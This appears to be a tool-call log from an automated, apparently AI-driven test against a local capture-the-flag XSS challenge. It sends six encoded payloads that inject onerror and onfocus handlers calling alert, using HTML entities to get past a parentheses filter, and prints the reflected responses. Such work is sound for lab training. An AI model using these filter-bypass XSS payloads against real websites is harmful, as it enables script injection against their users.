# Tool Call Report: batch_do_http_request

## Basic Info

- **Tool**: batch_do_http_request
- **Task**: 1-3
- **Identifier**: xss_entity_bypass_retry
- **Call ID**: 3KlJPDyERP32J8U4YIUnlQY0ZBi

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
base-url: http://127.0.0.1:32833
concurrent: 6
delay-seconds: 0
https: auto
max-body-size: 4096
method: GET
paths: |-
    /page?name=x%22%20onerror%3Dalert%26%2340%3B%27XSS%27%26%2341%3B
    /page?name=x%22%20onerror%3Dalert%26%2340%3BXSS%26%2341%3B
    /page?name=x%22%20onerror%3Dalert%26lpar%3B%27XSS%27%26rpar%3B
    /page?name=%26%2340%3Btest%26%2341%3B
    /page?name=x%22%20onfocus%3Dalert%26%2340%3B%27XSS%27%26%2341%3B%20autofocus%3D%22
    /page?name=x%22%20onerror%3D%22alert%26%2340%3B%27XSS%27%26%2341%3B%22
redirect-times: 0
timeout: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] === Batch HTTP Request Tool ===
[info] Total paths to test: 6
[info] Concurrency: 6, Delay: 0.00s, Timeout: 10s
[info] Starting concurrent batch requests...
[info] [2/6] /page?name=x%22%20onerror%3Dalert%26%2340%3BXSS%26%2341%3B -> Status: 200, Size: 925 bytes
[info] [1/6] /page?name=x%22%20onerror%3Dalert%26%2340%3B%27XSS%27%26%2341%3B -> Status: 200, Size: 927 bytes
[info] [3/6] /page?name=x%22%20onerror%3Dalert%26lpar%3B%27XSS%27%26rpar%3B -> Status: 200, Size: 929 bytes
[info] [6/6] /page?name=x%22%20onerror%3D%22alert%26%2340%3B%27XSS%27%26%2341%3B%22 -> Status: 200, Size: 929 bytes
[info] [4/6] /page?name=%26%2340%3Btest%26%2341%3B -> Status: 200, Size: 910 bytes
[info] [5/6] /page?name=x%22%20onfocus%3Dalert%26%2340%3B%27XSS%27%26%2341%3B%20autofocus%3D%22 -> Status: 500, Size: 290 bytes
[info] === Batch Request Summary ===
[info] Total: 6, Success: 6, Filtered: 0, Errors: 0
[info] Results saved to: /home/djx/yakit-projects/temp/batch-http-results-972989350.txt
[info] === Batch HTTP Request Results ===
Total Requests: 6
Successful: 6
Filtered: 0
Errors: 0

--- Request #2 ---
Path: /page?name=x%22%20onerror%3Dalert%26%2340%3BXSS%26%2341%3B
Status: 200
Size: 925 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
X-XSS-Protection: 0
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Thu, 10 Dec 2026 04:49:54 GMT
Content-Length: 925


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss20.css">
            <title>Dalgona - Star</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_star.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=name placeholder="Enter your name..." ><img src="x" onerror=alert&#40;XSS&#41;">
                </form>
            </div>
        </div>
    </html>


--- Request #1 ---
Path: /page?name=x%22%20onerror%3Dalert%26%2340%3B%27XSS%27%26%2341%3B
Status: 200
Size: 927 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
X-XSS-Protection: 0
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Thu, 10 Dec 2026 04:49:54 GMT
Content-Length: 927


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss20.css">
            <title>Dalgona - Star</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_star.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=name placeholder="Enter your name..." ><img src="x" onerror=alert&#40;'XSS'&#41;">
                </form>
            </div>
        </div>
    </html>


--- Request #3 ---
Path: /page?name=x%22%20onerror%3Dalert%26lpar%3B%27XSS%27%26rpar%3B
Status: 200
Size: 929 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
X-XSS-Protection: 0
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Thu, 10 Dec 2026 04:49:54 GMT
Content-Length: 929


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss20.css">
            <title>Dalgona - Star</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_star.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=name placeholder="Enter your name..." ><img src="x" onerror=alert&lpar;'XSS'&rpar;">
                </form>
            </div>
        </div>
    </html>


--- Request #6 ---
Path: /page?name=x%22%20onerror%3D%22alert%26%2340%3B%27XSS%27%26%2341%3B%22
Status: 200
Size: 929 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
X-XSS-Protection: 0
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Thu, 10 Dec 2026 04:49:54 GMT
Content-Length: 929


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss20.css">
            <title>Dalgona - Star</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_star.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=name placeholder="Enter your name..." ><img src="x" onerror="alert&#40;'XSS'&#41;"">
                </form>
            </div>
        </div>
    </html>


--- Request #4 ---
Path: /page?name=%26%2340%3Btest%26%2341%3B
Status: 200
Size: 910 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
X-XSS-Protection: 0
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Thu, 10 Dec 2026 04:49:54 GMT
Content-Length: 910


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss20.css">
            <title>Dalgona - Star</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_star.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=name placeholder="Enter your name..." ><img src="&#40;test&#41;">
                </form>
            </div>
        </div>
    </html>


--- Request #5 ---
Path: /page?name=x%22%20onfocus%3Dalert%26%2340%3B%27XSS%27%26%2341%3B%20autofocus%3D%22
Status: 500
Size: 290 bytes
HTTPS: false
Response:
HTTP/1.0 500 INTERNAL SERVER ERROR
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Thu, 10 Dec 2026 04:49:54 GMT
Content-Length: 290

<!DOCTYPE HTML PUBLIC "-//W3C//DTD HTML 3.2 Final//EN">
<title>500 Internal Server Error</title>
<h1>Internal Server Error</h1>
<p>The server encountered an internal error and was unable to complete your request. Either the server is overloaded or there is an error in the application.</p>



[info] 
=== Results Summary Table ===
[info] Index  Path                                               Status   Size      
[info] ----------------------------------------------------------------------
[info] 2      /page?name=x%22%20onerror%3Dalert%26%2340%3BX...   200      925       
[info] 1      /page?name=x%22%20onerror%3Dalert%26%2340%3B%...   200      927       
[info] 3      /page?name=x%22%20onerror%3Dalert%26lpar%3B%2...   200      929       
[info] 6      /page?name=x%22%20onerror%3D%22alert%26%2340%...   200      929       
[info] 4      /page?name=%26%2340%3Btest%26%2341%3B              200      910       
[info] 5      /page?name=x%22%20onfocus%3Dalert%26%2340%3B%...   500      290       
[info] 
=== Batch HTTP Request Complete ===
``````````

## STDERR

(empty)
